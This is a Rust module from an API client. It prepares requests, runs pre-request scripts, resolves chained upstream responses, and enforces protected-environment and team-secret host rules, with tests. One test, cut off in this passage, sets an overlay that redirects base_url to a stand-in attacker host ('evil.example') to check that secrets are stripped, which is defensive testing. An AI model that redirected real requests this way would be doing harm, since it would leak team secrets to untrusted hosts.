//! 一次发送的准备流程，app 的单请求发送、集合运行器与 CLI 共用。
//!
//! 顺序：文件夹合成（[`crate::folders::effective::compose`]，调用方先做）→ 前置操作在变量表
//! **副本**上执行 → 按副本替换草稿 →（若有）前置 JS 脚本 → 若脚本改动了变量再补做一次替换。
//! 副本只在请求确定能发出后由调用方提交。

use std::collections::HashMap;
use std::future::Future;
use std::pin::Pin;
use std::sync::Arc;
use std::sync::atomic::AtomicBool;

use bytes::Bytes;

use crate::auth::oauth2::TokenStore;
use crate::client_cert::ClientSet;
use crate::folders::Collections;
use crate::folders::effective::{ScriptUnit, compose_with_globals};
use crate::http;
use crate::model::{
    KeyValue, Method, PreOp, RequestDraft, RequestKind, SavedRequest, Ulid, Variable, VariableSets,
};
use crate::ops::{self, OpOutcome};
use crate::script::{self, ScriptRunOutcome};
use crate::vars::{self, Resolved, ResolverConfig};

pub use crate::vars::{CachedResponse, ResponseCache};

/// Maximum recursive depth when automatically executing upstream `$response.*` dependencies.
pub const MAX_CHAIN_DEPTH: usize = 4;

/// Errors that can occur while resolving declarative `$response.*` upstream dependencies.
#[derive(Debug, thiserror::Error, Clone, PartialEq, Eq)]
pub enum ChainError {
    #[error("chained request cycle detected: \"{0}\"")]
    Cycle(String),
    #[error("chained request depth exceeded maximum of {max} at \"{target}\"")]
    MaxDepth { max: usize, target: String },
    #[error("chained request not found: \"{0}\"")]
    NotFound(String),
    #[error("chained request \"{name}\" is not an HTTP request")]
    UnsupportedKind { name: String },
    #[error(
        "blocked mutating {} chained request \"{name}\" against protected environment \"{env}\"",
        method.as_str()
    )]
    ProtectedEnvironment {
        name: String,
        method: Method,
        env: String,
    },
    #[error("chained request \"{name}\" pre-request script failed: {reason}")]
    PreScript { name: String, reason: String },
    #[error("chained request \"{name}\" failed to prepare: {reason}")]
    Prepare { name: String, reason: String },
    #[error("chained request \"{name}\" failed: {reason}")]
    Transport { name: String, reason: String },
}

/// Options controlling [`resolve_chained_responses`].
#[derive(Debug, Clone, Default)]
pub struct ChainOptions {
    /// Current saved request ID (if any), seeded into the cycle-detection stack so a request
    /// referencing itself fails immediately with [`ChainError::Cycle`].
    pub current_request_id: Option<Ulid>,
    /// Allow mutating HTTP methods (POST / PUT / PATCH / DELETE) in upstream chained requests
    /// when the active environment (or any inherited ancestor) is marked `protected`.
    pub allow_protected: bool,
    /// Resolver configuration forwarded to upstream requests (e.g., 1Password CLI opt-in).
    pub resolver_config: ResolverConfig,
    /// Optional OAuth 2.0 token store shared with upstream requests.
    pub tokens: Option<TokenStore>,
}

/// Result of [`resolve_chained_responses`].
#[derive(Debug, Clone, Default)]
pub struct ChainResolution {
    /// Resolved `$response.*` token values keyed by trimmed expression head
    /// (e.g. `"$response.Login.body.$.token"` -> `"jwt-123"`).
    pub values: HashMap<String, String>,
    /// Saved request IDs that were freshly executed over HTTP during this resolution
    /// (in execution order; cache hits are not included).
    pub executed: Vec<Ulid>,
}

fn is_mutating_method(method: Method) -> bool {
    matches!(
        method,
        Method::Post | Method::Put | Method::Patch | Method::Delete
    )
}

/// [`prepare_send`] 的结果。
pub struct PreparedSend {
    /// 执行过前置操作 / 前置脚本的变量表副本；都没有时为 None，或前置脚本失败时也为 None（不提交）。
    /// 调用方要等请求真正能发出（`http::prepare` 成功）后再提交——发不出去就丢掉。
    pub next: Option<VariableSets>,
    /// 每条启用的前置操作一行。
    pub pre_results: Vec<(PreOp, OpOutcome)>,
    /// Pre-request JS script execution outcomes (root → leaf → request).
    pub pre_scripts: Vec<ScriptRunOutcome>,
    /// First pre-request script runtime/syntax error, if any.
    pub pre_script_error: Option<String>,
    /// 按副本替换后的草稿；`unresolved` 已并入前置操作值里的未解析名。
    pub resolved: Resolved,
}

/// 发送前的变量处理。`chain` 是请求所在文件夹的祖先链（根 → 叶）；`overlay` 是盖过一切的
/// 最高层变量（运行器的数据行，单请求发送时为空）。不改 `sets`。
pub fn prepare_send(
    draft: RequestDraft,
    sets: &VariableSets,
    chain: &[Ulid],
    overlay: &[Variable],
) -> PreparedSend {
    prepare_send_with_env(draft, sets, chain, sets.active_environment, overlay)
}

/// Same as [`prepare_send`], but variables resolve (and pre-ops write) against `env_id` instead of
/// the workspace's active environment, so a tab can pin its own environment.
///
/// The returned `next` keeps the original `active_environment`: committing it must never change
/// which environment the rest of the workspace follows.
pub fn prepare_send_with_env(
    draft: RequestDraft,
    sets: &VariableSets,
    chain: &[Ulid],
    env_id: Option<Ulid>,
    overlay: &[Variable],
) -> PreparedSend {
    let own_script = draft.pre_script.is_active().then(|| ScriptUnit {
        folder: None,
        code: draft.pre_script.code.clone(),
    });
    let units: &[ScriptUnit] = own_script.as_slice();
    prepare_send_with_scripts(draft, units, sets, chain, env_id, overlay, None)
}

/// Full pre-send pipeline taking composed pre-request JS units (inherited root → leaf + request).
pub fn prepare_send_with_scripts(
    draft: RequestDraft,
    pre_scripts: &[ScriptUnit],
    sets: &VariableSets,
    chain: &[Ulid],
    env_id: Option<Ulid>,
    overlay: &[Variable],
    cancel: Option<Arc<AtomicBool>>,
) -> PreparedSend {
    prepare_send_with_scripts_and_config(
        draft,
        pre_scripts,
        sets,
        chain,
        env_id,
        overlay,
        cancel,
        ResolverConfig::default(),
    )
}

/// Same as [`prepare_send_with_scripts`], accepting a [`ResolverConfig`] for opt-in external
/// secret providers (`{{$op.*}}`) and pre-resolved chained response values (`{{$response.*}}`).
#[allow(clippy::too_many_arguments)]
pub fn prepare_send_with_scripts_and_config(
    draft: RequestDraft,
    pre_scripts: &[ScriptUnit],
    sets: &VariableSets,
    chain: &[Ulid],
    env_id: Option<Ulid>,
    overlay: &[Variable],
    cancel: Option<Arc<AtomicBool>>,
    config: ResolverConfig,
) -> PreparedSend {
    let has_pre_ops = draft.pre_ops.iter().any(|o| o.enabled);

    // When host-restricted team secrets are present, resolve the request URL first using only
    // unrestricted variables (including pre-ops if any) and strip disallowed team secrets before
    // draft interpolation or pre-request script execution.
    let (scoped_sets, exposed_rules, stripped_secrets) = if sets.secret_host_rules.is_empty() {
        (None, Vec::new(), Vec::new())
    } else {
        let mut unrestricted = sets.without_host_restricted_secrets();
        unrestricted.active_environment = env_id;
        if has_pre_ops {
            let _ = ops::run_pre_ops_with(&draft.pre_ops, &mut unrestricted, chain, overlay);
        }
        let prelim_ctx = unrestricted
            .context_for_env(chain, env_id)
            .with_overlay(overlay);
        let prelim_url = vars::Resolver::with_config(&prelim_ctx, config.clone())
            .resolve(&draft.url)
            .into_owned();
        let scoped = sets.filter_for_target_url(&prelim_url, chain, env_id);
        (Some(scoped.sets), scoped.exposed_rules, scoped.stripped)
    };
    let effective_sets: &VariableSets = scoped_sets.as_ref().unwrap_or(sets);

    if !has_pre_ops && pre_scripts.is_empty() {
        return PreparedSend {
            next: None,
            pre_results: Vec::new(),
            pre_scripts: Vec::new(),
            pre_script_error: None,
            resolved: vars::resolve_draft_with_config(
                draft,
                &effective_sets
                    .context_for_env(chain, env_id)
                    .with_overlay(overlay),
                config,
            ),
        };
    }
    let mut next = effective_sets.clone();
    // Pre-ops address "the active environment"; point it at the tab's environment while they run.
    next.active_environment = env_id;
    let pre = if has_pre_ops {
        ops::run_pre_ops_with(&draft.pre_ops, &mut next, chain, overlay)
    } else {
        ops::PreReport::default()
    };
    let mut resolved = vars::resolve_draft_with_config(
        draft,
        &next.context_for_env(chain, env_id).with_overlay(overlay),
        config.clone(),
    );
    resolved.unresolved.extend(pre.unresolved);

    let mut script_outcomes = Vec::new();
    let mut script_error = None;
    if !pre_scripts.is_empty() {
        let report = script::run_pre_scripts(
            pre_scripts,
            &mut resolved.draft,
            &mut next,
            chain,
            env_id,
            overlay,
            cancel,
        );
        script_outcomes = report.outcomes;
        script_error = report.failed;
        if script_error.is_none() && report.vars_modified {
            // Re-resolve any `{{var}}` placeholders whose values were set or updated by the script.
            let second = vars::resolve_draft_with_config(
                resolved.draft,
                &next.context_for_env(chain, env_id).with_overlay(overlay),
                config,
            );
            resolved.draft = second.draft;
            resolved.unresolved = second.unresolved;
        }
        // Fail closed if a pre-script that had access to host-restricted team secrets redirected
        // the request to a host outside any exposed secret's `allowed_hosts`.
        if script_error.is_none() && !exposed_rules.is_empty() {
            let final_url = crate::model::normalize_url_for_host_check(&resolved.draft.url);
            if let Some((key, _)) = exposed_rules.iter().find(|(_, allowed)| {
                !crate::crypto::vault::host_allowed_for_url(allowed, &final_url)
            }) {
                script_error = Some(format!(
                    "blocked: pre-request script redirected request to \"{}\", which is not allowed for team secret \"{key}\"",
                    resolved.draft.url
                ));
            }
        }
    }

    next.active_environment = sets.active_environment;
    if script_error.is_none() && !stripped_secrets.is_empty() {
        next.restore_stripped_secrets(stripped_secrets);
    }
    let next = if script_error.is_some() {
        None
    } else {
        Some(next)
    };
    PreparedSend {
        next,
        pre_results: pre.results,
        pre_scripts: script_outcomes,
        pre_script_error: script_error,
        resolved,
    }
}

/// Scans `draft` (and transitively referenced variables) for `$response.*` tokens, reads hits
/// from `cache`, or automatically executes uncached upstream saved HTTP requests up to
/// [`MAX_CHAIN_DEPTH`] hops with cycle detection and protected-environment enforcement.
///
/// Never mutates disk or the caller's `sets`.
#[allow(clippy::too_many_arguments)]
pub async fn resolve_chained_responses(
    draft: &RequestDraft,
    chain: &[Ulid],
    requests: &[SavedRequest],
    collections: &Collections,
    global_headers: &[KeyValue],
    sets: &VariableSets,
    env_id: Option<Ulid>,
    clients: &ClientSet,
    cache: &ResponseCache,
    options: &ChainOptions,
) -> Result<ChainResolution, ChainError> {
    let mut visiting: Vec<Ulid> = options.current_request_id.into_iter().collect();
    let mut executed = Vec::new();
    let values = resolve_chain_inner(
        draft,
        chain,
        requests,
        collections,
        global_headers,
        sets,
        env_id,
        clients,
        cache,
        options,
        0,
        &mut visiting,
        &mut executed,
    )
    .await?;
    Ok(ChainResolution { values, executed })
}

type ChainFuture<'a> =
    Pin<Box<dyn Future<Output = Result<HashMap<String, String>, ChainError>> + Send + 'a>>;

#[allow(clippy::too_many_arguments)]
fn resolve_chain_inner<'a>(
    draft: &'a RequestDraft,
    chain: &'a [Ulid],
    requests: &'a [SavedRequest],
    collections: &'a Collections,
    global_headers: &'a [KeyValue],
    sets: &'a VariableSets,
    env_id: Option<Ulid>,
    clients: &'a ClientSet,
    cache: &'a ResponseCache,
    options: &'a ChainOptions,
    depth: usize,
    visiting: &'a mut Vec<Ulid>,
    executed: &'a mut Vec<Ulid>,
) -> ChainFuture<'a> {
    Box::pin(async move {
        let ctx = sets.context_for_env(chain, env_id);
        let tokens = vars::collect_draft_response_tokens(draft, Some(&ctx));
        if tokens.is_empty() {
            return Ok(HashMap::new());
        }

        let mut values = HashMap::new();
        for token in tokens {
            let Some(parsed) = vars::parse_response_ref(&token) else {
                continue;
            };
            let Some(target_req) = vars::find_saved_request(requests, parsed.target) else {
                return Err(ChainError::NotFound(parsed.target.to_string()));
            };
            if visiting.contains(&target_req.id) {
                return Err(ChainError::Cycle(target_req.name.clone()));
            }
            let cached = if let Some(hit) = cache.get(target_req.id, env_id) {
                hit
            } else {
                let next_depth = depth + 1;
                if next_depth > MAX_CHAIN_DEPTH {
                    return Err(ChainError::MaxDepth {
                        max: MAX_CHAIN_DEPTH,
                        target: target_req.name.clone(),
                    });
                }
                if target_req.draft.kind != RequestKind::Http {
                    return Err(ChainError::UnsupportedKind {
                        name: target_req.name.clone(),
                    });
                }
                let target_chain = collections.chain(target_req.folder);
                let (effective, sources) = compose_with_globals(
                    target_req.draft.clone(),
                    global_headers,
                    &collections.config_chain(target_req.folder),
                );
                if !options.allow_protected
                    && is_mutating_method(effective.method)
                    && let Some(env_name) = sets.protected_env_name(env_id)
                {
                    return Err(ChainError::ProtectedEnvironment {
                        name: target_req.name.clone(),
                        method: effective.method,
                        env: env_name.to_string(),
                    });
                }

                visiting.push(target_req.id);
                let upstream_res = resolve_chain_inner(
                    &effective,
                    &target_chain,
                    requests,
                    collections,
                    global_headers,
                    sets,
                    env_id,
                    clients,
                    cache,
                    options,
                    next_depth,
                    visiting,
                    executed,
                )
                .await;
                let upstream_values = match upstream_res {
                    Ok(v) => v,
                    Err(e) => {
                        visiting.pop();
                        return Err(e);
                    }
                };

                let pre_scripts = sources.effective_pre_scripts(&effective.pre_script);
                let mut child_config = options.resolver_config.clone();
                child_config.response_values = upstream_values;
                let prepared = prepare_send_with_scripts_and_config(
                    effective,
                    &pre_scripts,
                    sets,
                    &target_chain,
                    env_id,
                    &[],
                    None,
                    child_config,
                );
                if let Some(err) = prepared.pre_script_error {
                    visiting.pop();
                    return Err(ChainError::PreScript {
                        name: target_req.name.clone(),
                        reason: err,
                    });
                }
                if !options.allow_protected
                    && is_mutating_method(prepared.resolved.draft.method)
                    && let Some(env_name) = sets.protected_env_name(env_id)
                {
                    visiting.pop();
                    return Err(ChainError::ProtectedEnvironment {
                        name: target_req.name.clone(),
                        method: prepared.resolved.draft.method,
                        env: env_name.to_string(),
                    });
                }
                let mut http_req = match http::prepare(&prepared.resolved.draft) {
                    Ok(r) => r,
                    Err(e) => {
                        visiting.pop();
                        return Err(ChainError::Prepare {
                            name: target_req.name.clone(),
                            reason: e.to_string(),
                        });
                    }
                };
                http_req.tokens = options.tokens.clone();
                let client = match clients.select(&http_req.url) {
                    Ok(c) => c.get(prepared.resolved.draft.options.client_key()),
                    Err(e) => {
                        visiting.pop();
                        return Err(ChainError::Transport {
                            name: target_req.name.clone(),
                            reason: e.to_string(),
                        });
                    }
                };
                let resp = match http::execute(&client, http_req, None).await {
                    Ok(r) => r,
                    Err(e) => {
                        visiting.pop();
                        return Err(ChainError::Transport {
                            name: target_req.name.clone(),
                            reason: e.to_string(),
                        });
                    }
                };
                visiting.pop();

                let body = match resp.body {
                    http::BodyStore::Memory(b) => b,
                    http::BodyStore::Spilled { head, .. } => Bytes::copy_from_slice(&head),
                };
                let entry = CachedResponse {
                    status: resp.meta.status,
                    headers: resp.meta.headers,
                    body,
                };
                cache.insert(target_req.id, env_id, entry.clone());
                executed.push(target_req.id);
                entry
            };
            if let Some(val) = cached.extract(&parsed.selector) {
                values.insert(token, val);
            }
        }
        Ok(values)
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{Environment, PreOpKind, VarScope};

    fn sets() -> VariableSets {
        let env = Environment {
            id: Ulid::generate(),
            name: "dev".into(),
            variables: vec![Variable::new("host", "env.example")],
            color: None,
            protected: false,
            parent_id: None,
        };
        VariableSets {
            globals: vec![Variable::new("host", "global.example")],
            active_environment: Some(env.id),
            environments: vec![env],
            ..Default::default()
        }
    }

    fn draft(url: &str) -> RequestDraft {
        RequestDraft {
            url: url.into(),
            ..Default::default()
        }
    }

    /// 数据行变量在前置操作的值里也要能用（用行里的账号拼出鉴权值是常见写法）。
    #[test]
    fn pre_ops_see_the_overlay() {
        let mut d = draft("https://h/{{basic}}");
        d.pre_ops.push(PreOp {
            enabled: true,
            kind: PreOpKind::SetVariable {
                scope: VarScope::Global,
                key: "basic".into(),
                value: "{{user}}:{{pass}}".into(),
            },
        });
        let row = [Variable::new("user", "u"), Variable::new("pass", "p")];
        let p = prepare_send(d, &sets(), &[], &row);
        assert_eq!(p.resolved.draft.url, "https://h/u:p");
        assert!(
            p.resolved.unresolved.is_empty(),
            "{:?}",
            p.resolved.unresolved
        );
    }

    #[test]
    fn prepare_send_without_pre_ops_does_not_clone() {
        let p = prepare_send(draft("https://{{host}}/{{nope}}"), &sets(), &[], &[]);
        assert!(p.next.is_none());
        assert!(p.pre_results.is_empty());
        assert_eq!(p.resolved.draft.url, "https://env.example/{{nope}}");
        assert!(p.resolved.unresolved.contains("nope"));
    }

    #[test]
    fn prepare_send_runs_pre_ops_on_copy() {
        let base = sets();
        let mut d = draft("https://{{host}}/{{token}}");
        d.pre_ops.push(PreOp {
            enabled: true,
            kind: PreOpKind::SetVariable {
                scope: VarScope::Global,
                key: "token".into(),
                value: "t-1".into(),
            },
        });
        let p = prepare_send(d, &base, &[], &[]);
        assert_eq!(p.resolved.draft.url, "https://env.example/t-1");
        let next = p.next.expect("有前置操作就有副本");
        assert!(next.globals.iter().any(|v| v.key == "token"));
        assert!(!base.globals.iter().any(|v| v.key == "token"), "原表不变");
        assert_eq!(p.pre_results.len(), 1);
    }

    #[test]
    fn overlay_beats_environment() {
        let row = vec![Variable::new("host", "data.example")];
        let p = prepare_send(draft("https://{{host}}/"), &sets(), &[], &row);
        assert_eq!(p.resolved.draft.url, "https://data.example/");
    }

    #[test]
    fn prepare_send_with_env_resolves_against_the_chosen_environment() {
        let mut base = sets();
        let other = Environment {
            id: Ulid::generate(),
            name: "prod".into(),
            variables: vec![Variable::new("host", "prod.example")],
            color: None,
            protected: false,
            parent_id: None,
        };
        let other_id = other.id;
        base.environments.push(other);
        let global_env = base.active_environment;

        let p = prepare_send_with_env(draft("https://{{host}}/"), &base, &[], Some(other_id), &[]);
        assert_eq!(p.resolved.draft.url, "https://prod.example/");
        let p = prepare_send_with_env(draft("https://{{host}}/"), &base, &[], None, &[]);
        assert_eq!(p.resolved.draft.url, "https://global.example/");
        assert_eq!(base.active_environment, global_env);
    }

    #[test]
    fn pre_ops_write_the_tab_environment_without_touching_the_global_one() {
        let mut base = sets();
        let other = Environment {
            id: Ulid::generate(),
            name: "prod".into(),
            variables: Vec::new(),
            color: None,
            protected: false,
            parent_id: None,
        };
        let other_id = other.id;
        base.environments.push(other);
        let global_env = base.active_environment;

        let mut d = draft("https://h/{{token}}");
        d.pre_ops.push(PreOp {
            enabled: true,
            kind: PreOpKind::SetVariable {
                scope: VarScope::Environment,
                key: "token".into(),
                value: "t-prod".into(),
            },
        });
        let p = prepare_send_with_env(d, &base, &[], Some(other_id), &[]);
        assert_eq!(p.resolved.draft.url, "https://h/t-prod");
        let next = p.next.expect("pre-ops produce a copy");
        assert_eq!(
            next.active_environment, global_env,
            "committing the copy must not move the global environment"
        );
        assert!(
            next.env(Some(other_id))
                .unwrap()
                .variables
                .iter()
                .any(|v| v.key == "token" && v.value == "t-prod")
        );
        assert!(
            !next
                .active_env()
                .unwrap()
                .variables
                .iter()
                .any(|v| v.key == "token"),
            "the globally active environment is untouched"
        );
    }

    #[test]
    fn pre_script_modifies_vars_and_re_resolves_placeholders() {
        let mut base = sets();
        base.globals.push(Variable::new("secret", "topsecret"));
        let mut d = draft("https://{{host}}/items");
        d.headers
            .push(crate::model::KeyValue::new("X-Signed", "{{computed_sig}}"));
        d.pre_script = crate::model::ScriptSlot {
            enabled: true,
            code: "env.set('computed_sig', crypto.sha256(vars.get('secret')));".into(),
        };
        let p = prepare_send_with_env(d, &base, &[], base.active_environment, &[]);
        assert_eq!(p.pre_script_error, None);
        assert!(
            p.resolved.unresolved.is_empty(),
            "{:?}",
            p.resolved.unresolved
        );
        let expected = crate::script::crypto::sha256_digest(
            b"topsecret",
            crate::script::crypto::DigestEncoding::Hex,
        );
        assert_eq!(p.resolved.draft.headers[0].value, expected);
        assert!(p.next.is_some());

        // Failing pre-script discards `next` so partial variable mutations are not committed.
        let mut bad = draft("https://{{host}}/items");
        bad.pre_script = crate::model::ScriptSlot {
            enabled: true,
            code: "env.set('partial', '1'); throw new Error('boom');".into(),
        };
        let failed = prepare_send_with_env(bad, &base, &[], base.active_environment, &[]);
        assert!(failed.pre_script_error.as_deref().unwrap().contains("boom"));
        assert!(failed.next.is_none());
    }

    #[tokio::test]
    async fn chained_responses_auto_execute_cache_and_apply_pipes() {
        use wiremock::matchers::{header, method, path};
        use wiremock::{Mock, MockServer, ResponseTemplate};

        let server = MockServer::start().await;
        Mock::given(method("POST"))
            .and(path("/login"))
            .respond_with(
                ResponseTemplate::new(200)
                    .insert_header("X-Session", "sess-77")
                    .set_body_json(serde_json::json!({ "data": { "token": "jwt-abc" } })),
            )
            .expect(1)
            .mount(&server)
            .await;

        Mock::given(method("GET"))
            .and(path("/profile"))
            .and(header("authorization", "Bearer jwt-abc"))
            .respond_with(
                ResponseTemplate::new(200)
                    .set_body_json(serde_json::json!({ "user": { "id": 42 } })),
            )
            .expect(1)
            .mount(&server)
            .await;

        let login = SavedRequest::new(
            "Login",
            RequestDraft {
                method: Method::Post,
                url: "{{base}}/login".into(),
                ..Default::default()
            },
        );
        let profile = SavedRequest::new(
            "Profile",
            RequestDraft {
                method: Method::Get,
                url: "{{base}}/profile".into(),
                headers: vec![KeyValue::new(
                    "Authorization",
                    "Bearer {{$response.Login.body.$.data.token}}",
                )],
                ..Default::default()
            },
        );
        let requests = vec![login.clone(), profile.clone()];
        let collections = Collections::default();
        let sets = VariableSets {
            globals: vec![
                Variable::new("base", server.uri()),
                Variable::new("auth_hdr", "Bearer {{$response.Login.body.$.data.token}}"),
            ],
            ..Default::default()
        };
        let clients = http::build_client_set(&crate::model::RequestSettings::default(), None);
        let cache = ResponseCache::new();

        // Target draft references BOTH Profile (2-hop chain) and Login (cached after Profile runs),
        // plus transitive variable `auth_hdr` and pipes.
        let target = RequestDraft {
            url: format!(
                "{{{{base}}}}/users/{{{{$response.{}.body.$.user.id}}}}?s={{{{$response.Login.status}}}}",
                profile.id
            ),
            headers: vec![
                KeyValue::new("Authorization", "{{auth_hdr}}"),
                KeyValue::new(
                    "X-Sess-B64",
                    "{{$response.Login.header.x-session | base64}}",
                ),
            ],
            ..Default::default()
        };

        let res = resolve_chained_responses(
            &target,
            &[],
            &requests,
            &collections,
            &[],
            &sets,
            None,
            &clients,
            &cache,
            &ChainOptions::default(),
        )
        .await
        .unwrap();
        // Login ran first, then Profile; both ran only once (verified by wiremock expect(1)).
        assert_eq!(res.executed, vec![login.id, profile.id]);

        let prepared = prepare_send_with_scripts_and_config(
            target.clone(),
            &[],
            &sets,
            &[],
            None,
            &[],
            None,
            ResolverConfig::default().with_response_values(res.values),
        );
        assert!(
            prepared.resolved.unresolved.is_empty(),
            "{:?}",
            prepared.resolved.unresolved
        );
        assert_eq!(
            prepared.resolved.draft.url,
            format!("{}/users/42?s=200", server.uri())
        );
        assert_eq!(prepared.resolved.draft.headers[0].value, "Bearer jwt-abc");
        assert_eq!(prepared.resolved.draft.headers[1].value, "c2Vzcy03Nw==");

        // Second call with the same cache hits cache and executes zero upstream requests.
        let second = resolve_chained_responses(
            &target,
            &[],
            &requests,
            &collections,
            &[],
            &sets,
            None,
            &clients,
            &cache,
            &ChainOptions::default(),
        )
        .await
        .unwrap();
        assert!(second.executed.is_empty());
    }

    #[tokio::test]
    async fn chained_responses_detect_cycles_enforce_max_depth_and_guard_protected_envs() {
        use wiremock::matchers::{method, path};
        use wiremock::{Mock, MockServer, ResponseTemplate};

        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .and(path("/ok"))
            .respond_with(ResponseTemplate::new(200).set_body_json(serde_json::json!({"v": "ok"})))
            .mount(&server)
            .await;
        Mock::given(method("POST"))
            .and(path("/mutate"))
            .respond_with(ResponseTemplate::new(201).set_body_json(serde_json::json!({"id": 7})))
            .mount(&server)
            .await;

        let collections = Collections::default();
        let clients = http::build_client_set(&crate::model::RequestSettings::default(), None);

        // 1. Cycle detection: A -> B -> A
        let req_a = SavedRequest::new(
            "ReqA",
            RequestDraft {
                url: format!("{}/ok?b={{{{$response.ReqB.body.$.v}}}}", server.uri()),
                ..Default::default()
            },
        );
        let req_b = SavedRequest::new(
            "ReqB",
            RequestDraft {
                url: format!("{}/ok?a={{{{$response.ReqA.body.$.v}}}}", server.uri()),
                ..Default::default()
            },
        );
        let err = resolve_chained_responses(
            &req_a.draft,
            &[],
            &[req_a.clone(), req_b.clone()],
            &collections,
            &[],
            &VariableSets::default(),
            None,
            &clients,
            &ResponseCache::new(),
            &ChainOptions {
                current_request_id: Some(req_a.id),
                ..Default::default()
            },
        )
        .await
        .unwrap_err();
        assert_eq!(err, ChainError::Cycle("ReqA".into()));

        // 2. Max depth 4: R0 -> R1 -> R2 -> R3 -> R4 succeeds; adding R5 fails with MaxDepth.
        let r5 = SavedRequest::new(
            "R5",
            RequestDraft {
                url: format!("{}/ok", server.uri()),
                ..Default::default()
            },
        );
        let r4 = SavedRequest::new(
            "R4",
            RequestDraft {
                url: format!("{}/ok?x={{{{$response.R5.body.$.v}}}}", server.uri()),
                ..Default::default()
            },
        );
        let r3 = SavedRequest::new(
            "R3",
            RequestDraft {
                url: format!("{}/ok?x={{{{$response.R4.body.$.v}}}}", server.uri()),
                ..Default::default()
            },
        );
        let r2 = SavedRequest::new(
            "R2",
            RequestDraft {
                url: format!("{}/ok?x={{{{$response.R3.body.$.v}}}}", server.uri()),
                ..Default::default()
            },
        );
        let r1 = SavedRequest::new(
            "R1",
            RequestDraft {
                url: format!("{}/ok?x={{{{$response.R2.body.$.v}}}}", server.uri()),
                ..Default::default()
            },
        );
        let r0_draft = RequestDraft {
            url: format!("{}/ok?x={{{{$response.R1.body.$.v}}}}", server.uri()),
            ..Default::default()
        };
        let depth_err = resolve_chained_responses(
            &r0_draft,
            &[],
            &[r1.clone(), r2.clone(), r3.clone(), r4.clone(), r5.clone()],
            &collections,
            &[],
            &VariableSets::default(),
            None,
            &clients,
            &ResponseCache::new(),
            &ChainOptions::default(),
        )
        .await
        .unwrap_err();
        assert_eq!(
            depth_err,
            ChainError::MaxDepth {
                max: MAX_CHAIN_DEPTH,
                target: "R5".into(),
            }
        );

        // 4 hops (R1 -> R2 -> R3 -> R4 -> R5, starting from R1) succeeds!
        let ok_4 = resolve_chained_responses(
            &r1.draft,
            &[],
            &[r1.clone(), r2, r3, r4, r5],
            &collections,
            &[],
            &VariableSets::default(),
            None,
            &clients,
            &ResponseCache::new(),
            &ChainOptions {
                current_request_id: Some(r1.id),
                ..Default::default()
            },
        )
        .await
        .unwrap();
        assert_eq!(ok_4.executed.len(), 4);

        // 3. Protected environment guard (including inherited protection from parent environment!)
        let mut prod_parent = Environment::new("ProdBase");
        prod_parent.protected = true;
        let mut prod_child = Environment::new("ProdUS");
        prod_child.parent_id = Some(prod_parent.id);
        let env_id = prod_child.id;
        let protected_sets = VariableSets {
            environments: vec![prod_parent, prod_child],
            active_environment: Some(env_id),
            ..Default::default()
        };
        let mutator = SavedRequest::new(
            "CreateSession",
            RequestDraft {
                method: Method::Post,
                url: format!("{}/mutate", server.uri()),
                ..Default::default()
            },
        );
        let caller = RequestDraft {
            url: format!(
                "{}/ok?id={{{{$response.CreateSession.body.$.id}}}}",
                server.uri()
            ),
            ..Default::default()
        };
        let blocked = resolve_chained_responses(
            &caller,
            &[],
            std::slice::from_ref(&mutator),
            &collections,
            &[],
            &protected_sets,
            Some(env_id),
            &clients,
            &ResponseCache::new(),
            &ChainOptions::default(),
        )
        .await
        .unwrap_err();
        assert_eq!(
            blocked,
            ChainError::ProtectedEnvironment {
                name: "CreateSession".into(),
                method: Method::Post,
                env: "ProdBase".into(),
            }
        );

        // Pre-script mutating a GET request into POST must also be blocked on protected envs.
        let mut script_mutator = SavedRequest::new(
            "ScriptedMutate",
            RequestDraft {
                method: Method::Get,
                url: format!("{}/mutate", server.uri()),
                pre_script: crate::model::ScriptSlot {
                    enabled: true,
                    code: r#"request.setMethod("POST");"#.to_string(),
                },
                ..Default::default()
            },
        );
        script_mutator.draft.method = Method::Get;
        let script_caller = RequestDraft {
            url: format!(
                "{}/ok?id={{{{$response.ScriptedMutate.body.$.id}}}}",
                server.uri()
            ),
            ..Default::default()
        };
        let blocked_script = resolve_chained_responses(
            &script_caller,
            &[],
            &[script_mutator],
            &collections,
            &[],
            &protected_sets,
            Some(env_id),
            &clients,
            &ResponseCache::new(),
            &ChainOptions::default(),
        )
        .await
        .unwrap_err();
        assert_eq!(
            blocked_script,
            ChainError::ProtectedEnvironment {
                name: "ScriptedMutate".into(),
                method: Method::Post,
                env: "ProdBase".into(),
            }
        );

        // Allowed when allow_protected is explicitly true.
        let allowed = resolve_chained_responses(
            &caller,
            &[],
            &[mutator],
            &collections,
            &[],
            &protected_sets,
            Some(env_id),
            &clients,
            &ResponseCache::new(),
            &ChainOptions {
                allow_protected: true,
                ..Default::default()
            },
        )
        .await
        .unwrap();
        assert_eq!(
            allowed
                .values
                .get("$response.CreateSession.body.$.id")
                .map(String::as_str),
            Some("7")
        );
    }

    #[test]
    fn prepare_send_enforces_team_secret_host_rules_across_templates_overlays_and_scripts() {
        let mut env = Environment::new("Prod");
        let env_id = env.id;
        env.variables
            .push(Variable::new("base_url", "https://api.company.com"));
        let shared = VariableSets {
            environments: vec![env],
            active_environment: Some(env_id),
            ..Default::default()
        };
        let mut team = crate::crypto::vault::TeamSecrets::default();
        team.environments
            .entry(env_id)
            .or_default()
            .push(crate::crypto::vault::TeamSecretEntry {
                key: "TEAM_KEY".into(),
                value: "super-team-secret".into(),
                allowed_hosts: vec!["*.company.com".into()],
                conceal_in_ui: true,
                description: String::new(),
            });

        // Compose with `target_url = None` (matching CLI, MCP, and desktop workspace snapshots).
        let eff = vars::compose_effective_variables(
            &shared,
            &crate::workspace::LocalVariableOverrides::default(),
            &crate::crypto::vault::LocalSecrets::default(),
            &team,
            None,
        );
        assert!(!eff.sets.secret_host_rules.is_empty());

        // 1. Templated URL resolving to allowed host receives the team secret.
        let ok_draft = RequestDraft {
            url: "{{base_url}}/v1/items".into(),
            headers: vec![KeyValue::new("X-Key", "{{TEAM_KEY}}")],
            ..Default::default()
        };
        let ok = prepare_send_with_env(ok_draft.clone(), &eff.sets, &[], Some(env_id), &[]);
        assert!(ok.pre_script_error.is_none());
        assert_eq!(ok.resolved.draft.url, "https://api.company.com/v1/items");
        assert_eq!(ok.resolved.draft.headers[0].value, "super-team-secret");

        // 2. Variable overlay redirecting `base_url` to an untrusted host strips TEAM_KEY BEFORE
        // interpolation and BEFORE pre-scripts run (preventing MCP/CLI overlay exfiltration).
        let hostile_overlay = vec![Variable::new("base_url", "https://evil.example")];
